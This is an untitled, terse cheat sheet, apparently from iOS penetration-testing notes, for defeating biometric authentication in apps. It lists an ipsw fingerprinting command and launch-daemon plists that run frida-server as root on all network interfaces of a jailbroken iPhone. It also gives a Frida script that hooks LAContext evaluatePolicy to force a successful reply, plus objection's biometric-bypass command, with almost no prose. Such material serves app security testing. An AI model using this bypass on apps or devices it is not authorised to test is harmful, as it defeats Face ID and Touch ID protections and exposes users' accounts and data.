- Using ipsw to fingerprint local authentication

```ruby
ipsw macho info NAME | grep 'LocalAuthentication'
```

- Running frida server on your iphone

```ruby
nano /var/jb/Library/LaunchDaemons/re.frida.server.plist
```

```ruby
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
        <key>ExecuteAllowed</key>
        <true/>
        <key>KeepAlive</key>
        <true/>
        <key>Label</key>
        <string>re.frida.server</string>
        <key>POSIXSpawnType</key>
        <string>Interactive</string>
        <key>Program</key>
        <string>/var/containers/Bundle/Application/.jbroot-018BF8B46FDB0B79/var/jb/usr/sbin/frida-server</string>
        <key>ProgramArguments</key>
        <array>
                <string>/var/jb/usr/sbin/frida-server</string>
                <string>--listen</string>
                <string>0.0.0.0</string>
        </array>
        <key>RunAtLoad</key>
        <true/>
        <key>ThrottleInterval</key>
        <integer>5</integer>
        <key>UserName</key>
        <string>root</string>
        <key>__Patched</key>
        <true/>
</dict>
</plist>
```

```ruby
launchctl unload /var/jb/Library/LaunchDaemons/re.frida.server.plist
```

```ruby
launchctl load /var/jb/Library/LaunchDaemons/re.frida.server.plist
```

- Stopping frida server on your iphone

```ruby
nano /var/jb/Library/LaunchDaemons/re.frida.server.plist
```

```ruby
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
        <key>ExecuteAllowed</key>
        <true/>
        <key>KeepAlive</key>
        <false/>
        <key>Label</key>
        <string>re.frida.server</string>
        <key>POSIXSpawnType</key>
        <string>Interactive</string>
        <key>Program</key>
        <string>/var/containers/Bundle/Application/.jbroot-018BF8B46FDB0B79/var/jb/usr/sbin/frida-server</string>
        <key>ProgramArguments</key>
        <array>
                <string>/var/jb/usr/sbin/frida-server</string>
                <string>--listen</string>
                <string>0.0.0.0</string>
        </array>
        <key>RunAtLoad</key>
        <false/>
        <key>ThrottleInterval</key>
        <integer>5</integer>
        <key>UserName</key>
        <string>root</string>
        <key>__Patched</key>
        <true/>
</dict>
</plist>
```

```ruby
launchctl unload /var/jb/Library/LaunchDaemons/re.frida.server.plist
```

```ruby
launchctl load /var/jb/Library/LaunchDaemons/re.frida.server.plist
```

- Using ideviceinstaller to get the application name

```ruby
ideviceinstaller list --user
```

- Using frida to bypass  biometric

```ruby
if (ObjC.available) {
    var evalPolicy = LAContext['- evaluatePolicy:localizedReason:reply:'];
    Interceptor.attach(evalPolicy.implementation, {
        onEnter: function(args) {
            var replyBlock = new ObjC.Block(args[4]);
            replyBlock.implementation = function(error, value){
	            var reply =  replyBlock(1,null);
	            return reply;
            }
        }
    });
} else {
    console.log("Objective-C runtime not available");
}
```

```ruby
frida --usb --file 'FULL BUNDLE ID' --load file.js
```

- Using objection to bypass biometric

```ruby
objection --name "APPLICATION NAME" start
```

```ruby
ios ui biometrics_bypass
```

